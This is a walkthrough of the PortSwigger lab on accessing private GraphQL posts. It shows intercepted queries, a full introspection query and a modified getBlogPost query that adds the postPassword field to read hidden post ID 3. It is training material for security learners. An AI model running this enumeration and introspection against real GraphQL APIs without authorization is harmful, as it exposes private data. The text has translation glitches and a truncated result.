---
title: "Access to Private GraphQL Posts | PortSwigger"
description: >-
  Access to Private GraphQL Posts notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: diagram-project
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Access to Private GraphQL Posts

### Accessing Private GraphQL Posts

{% embed URL="https://portswigger.net/web-security/GraphQL/lab-GraphQL-reading-private-posts" %}

#### Objective of the Lab

The blog page contains an article **hidden** (not listed) containing a **secret password**. To validate the lab, you must **find this private post** and then **submit the password**.

### 1) GraphQL Traffic Reconnaissance

Upon arriving on the main blog page, a GraphQL request is sent in the background (via the **Network** or **Burp** tab):

* Endpoint: `POST /GraphQL/v1`
* Operation: `getBlogSummaries`

<figure><img src="../../.gitbook/assets/{EB412B60-B633-49D1-86BA-53EC78F6A3F7}.png" alt=""><figcaption></figcaption></figure>

Example of intercepted request:

{% code overflow="wrap" expandable="true" %}
```graphql
{
  "query": "/nquery getBlogSummaries {/n    getAllBlogPosts {/n        image/n        title/n        summary/n        id/n    }/n}",
  "operationName": "getBlogSummaries"
}
```
{% endcode %}

This query returns visible posts and their `id`. It is noted that the list contains pages/posts **1, 2, 4 and 5**, but that **failure to do so 3** → very good indicator of a post **private / hidden**.

<figure><img src="../../.gitbook/assets/{0E2CA78B-2D08-49FF-B002-E2652D6856CF}.png" alt=""><figcaption></figcaption></figure>

#### 2) Recovery of a Post by ID

When you open an article, the application sends another query that retrieves the complete content from the ID:

```graphql
{
  "query": "/n    query getBlogPost($id: Int!) {/n        getBlogPost(id: $id) {/n            image/n            title/n            author/n            date/n            paragraphs/n        }/n    }",
  "operationName": "getBlogPost",
  "variables": {
    "id": 2
  }
}
```

This confirms that we can **enumerate** posts by modifying `variables.id`.

#### 3) Introspection to Discover the Diagram

<figure><img src="../../.gitbook/assets/{558A8362-702C-42E2-8F59-9D0688737640}.png" alt=""><figcaption></figcaption></figure>

To see all available properties, we use the**Introspection Query** (e.g. via **InQL**, **GraphQL tab**, or a standard payload):

```graphql
query IntrospectionQuery {
    __schema {
        queryType {
            name
        }
        mutationType {
            name
        }
        subscriptionType {
            name
        }
        types {
            ...FullType
        }
        directives {
            name
            description
            locations
            args {
                ...InputValue
            }
        }
    }
}

fragment FullType on __Type {
    kind
    name
    description
    fields(includeDeprecated: true) {
        name
        description
        args {
            ...InputValue
        }
        type {
            ...TypeRef
        }
        isDeprecated
        deprecationReason
    }
    inputFields {
        ...InputValue
    }
    interfaces {
        ...TypeRef
    }
    enumValues(includeDeprecated: true) {
        name
        description
        isDeprecated
        deprecationReason
    }
    possibleTypes {
        ...TypeRef
    }
}

fragment InputValue on __InputValue {
    name
    description
    type {
        ...TypeRef
    }
    defaultValue
}

fragment TypeRef on __Type {
    kind
    name
    ofType {
        kind
        name
        ofType {
            kind
            name
            ofType {
                kind
                name
            }
        }
    }
}gra
```

Answer: **200 OK**, very large (over 1000 lines).

<figure><img src="../../.gitbook/assets/{3A6E2487-642B-428F-99DF-CD12076F0C86}.png" alt=""><figcaption></figcaption></figure>

The analysis reveals an interesting field: **`postPassword`**.

<figure><img src="../../.gitbook/assets/{7419BEF8-C00F-4996-BB47-E5349B5C3D35}.png" alt=""><figcaption></figcaption></figure>

### (4) Extraction of Hidden Post (ID 3)

Reboot `getBlogPost` by adding the `postPassword` field, then target the missing ID (**3**):

```graphql
    query getBlogPost($id: Int!) {
        getBlogPost(id: $id) {
            image
            title
            author
            date
            paragraphs
            postPassword
        }
    }
```

Variables :

```json
{
    "id":3
}
```

<figure><img src="../../.gitbook/assets/{016514D7-BD55-4469-B1C8-9136E8E8CBEC}.png" alt=""><figcaption></figcaption></figure>

Result: the answer contains the value of **`postPassword`** → c

<figure><img src="../../.gitbook/assets/{13372169-4EF1-400C-8588-57AF325394FB}.png" alt=""><figcaption></figcaption></figure>
